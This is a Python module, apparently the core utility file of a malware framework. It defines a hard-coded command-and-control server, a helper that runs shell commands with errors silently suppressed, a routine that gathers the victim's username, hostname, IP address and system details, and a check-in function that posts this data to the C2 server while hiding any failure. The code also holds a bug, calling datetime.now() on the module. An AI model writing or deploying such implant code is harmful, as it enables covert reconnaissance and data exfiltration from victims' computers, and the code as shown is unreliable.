# core_utils.py
import os
import sys
import subprocess
import platform
import socket
import datetime
import getpass
import psutil
import json
import requests

SYSTEM = platform.system().lower()

# Central command server (C2) used by payload modules
CENTRAL_SERVER = "http://192.168.43.3:5000"


def run(cmd, shell=False, capture=True):
    try:
        result = subprocess.run(
            cmd, shell=shell, capture_output=capture, text=True,
            encoding='utf-8', errors='replace'
        )
        return result.stdout.strip()
    except:
        return ""

def get_system_info():
    return {
        "time": datetime.now().isoformat(),
        "user": getpass.getuser(),
        "hostname": socket.gethostname(),
        "ip": socket.gethostbyname(socket.gethostname()),
        "os": platform.platform(),
        "cpu_count": psutil.cpu_count(),
        "ram_gb": round(psutil.virtual_memory().total / (1024**3), 1)
    }


def report_to_c2(data: dict, path: str = "/checkin"):
    """Send structured status updates to the central command server."""
    try:
        url = f"{CENTRAL_SERVER.rstrip('/')}{path}"
        payload = {**get_system_info(), **data}
        requests.post(url, json=payload, timeout=8)
    except:
        pass